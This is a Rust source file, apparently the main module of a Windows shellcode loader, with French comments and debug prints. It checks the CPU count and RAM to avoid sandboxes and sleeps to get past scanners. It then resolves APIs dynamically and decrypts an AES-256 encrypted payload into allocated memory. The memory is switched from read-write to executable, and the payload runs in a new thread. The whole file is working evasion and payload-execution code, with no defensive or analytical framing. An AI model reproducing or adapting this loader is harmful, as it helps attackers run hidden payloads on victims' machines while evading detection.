mod crypto;
mod payload;
mod resolve;

use std::ffi::c_void;
use std::ptr;
use std::io::{self, Read};

#[repr(C)]
struct SystemInfo {
    processor_architecture: u16, reserved: u16, page_size: u32,
    minimum_application_address: *mut c_void, maximum_application_address: *mut c_void,
    active_processor_mask: usize, number_of_processors: u32, processor_type: u32,
    allocation_granularity: u32, processor_level: u16, processor_revision: u16,
}

#[repr(C)]
struct MemoryStatusEx {
    length: u32, memory_load: u32, total_phys: u64, avail_phys: u64,
    total_page_file: u64, avail_page_file: u64, total_virtual: u64,
    avail_virtual: u64, avail_extended_virtual: u64,
}

#[link(name = "kernel32")]
extern "system" {
    fn GetSystemInfo(lp_system_info: *mut SystemInfo);
    fn GlobalMemoryStatusEx(lp_buffer: *mut MemoryStatusEx) -> i32;
    fn Sleep(dw_milliseconds: u32);
}

fn environment_is_plausible() -> bool {
    unsafe {
        let mut si: SystemInfo = std::mem::zeroed();
        GetSystemInfo(&mut si);
        if si.number_of_processors < 2 { return false; }

        let mut ms: MemoryStatusEx = std::mem::zeroed();
        ms.length = std::mem::size_of::<MemoryStatusEx>() as u32;
        if GlobalMemoryStatusEx(&mut ms) == 0 { return false; }
        if ms.total_phys < (2 * 1024 * 1024 * 1024) { return false; }
    }
    true
}

fn main() -> Result<(), String> {
    let encrypted_len = payload::ENC_PAYLOAD.len();
    println!("[DEBUG] 1. Encrypted payload length: {} bytes", encrypted_len);

    if !environment_is_plausible() {
        eprintln!("[DEBUG] Environment not plausible. Exiting.");
        return Ok(());
    }
    println!("[DEBUG] 2. Environment OK.");

    unsafe { Sleep(2000) };
    println!("[DEBUG] 3. Sleep finished. Resolving APIs...");

    let api = unsafe { resolve::ApiSet::load()? };
    println!("[DEBUG] 4. APIs resolved.");

    // Allocation RW (PAGE_READWRITE = 0x04)
    let mem = unsafe { (api.virtual_alloc)(ptr::null_mut(), encrypted_len, 0x3000, 0x04) };
    if mem.is_null() { return Err("VirtualAlloc failed".into()); }
    println!("[DEBUG] 5. RW Buffer at {:p}", mem);

    // Copie et Déchiffrement AES-256
    let actual_len = unsafe {
        ptr::copy_nonoverlapping(payload::ENC_PAYLOAD.as_ptr(), mem as *mut u8, encrypted_len);
        let slice = std::slice::from_raw_parts_mut(mem as *mut u8, encrypted_len);
        crypto::aes_cbc_decrypt_inplace(slice, &crypto::KEY, &crypto::IV)
    };
    println!("[DEBUG] 6. Payload decrypted. Length: {}", actual_len);

    // Passage en RX (PAGE_EXECUTE_READ = 0x20)
    let mut old_protect = 0u32;
    let ok = unsafe { (api.virtual_protect)(mem, actual_len, 0x20, &mut old_protect) };
    if ok == 0 { return Err("VirtualProtect(RX) failed".into()); }
    println!("[DEBUG] 7. Memory set to RX. Executing...");

    // Exécution
    let start_fn: Option<unsafe extern "system" fn(*mut c_void) -> u32> = unsafe { std::mem::transmute(mem) };
    let h_thread = unsafe { (api.create_thread)(ptr::null_mut(), 0, start_fn, ptr::null_mut(), 0, ptr::null_mut()) };
    
    if h_thread.is_null() { return Err("CreateThread failed".into()); }
    println!("[DEBUG] 8. Thread created: {:p}", h_thread);

    let wait = unsafe { (api.wait_for_single_object)(h_thread, 0xFFFF_FFFF) };
    println!("[DEBUG] 9. Thread finished (status = {:#x})", wait);

    unsafe { (api.close_handle)(h_thread) };
    
    println!("\nAppuie sur Entrée pour quitter...");
    let mut buffer = [0u8; 1];
    let _ = io::stdin().read(&mut buffer);
    std::process::exit(0);
}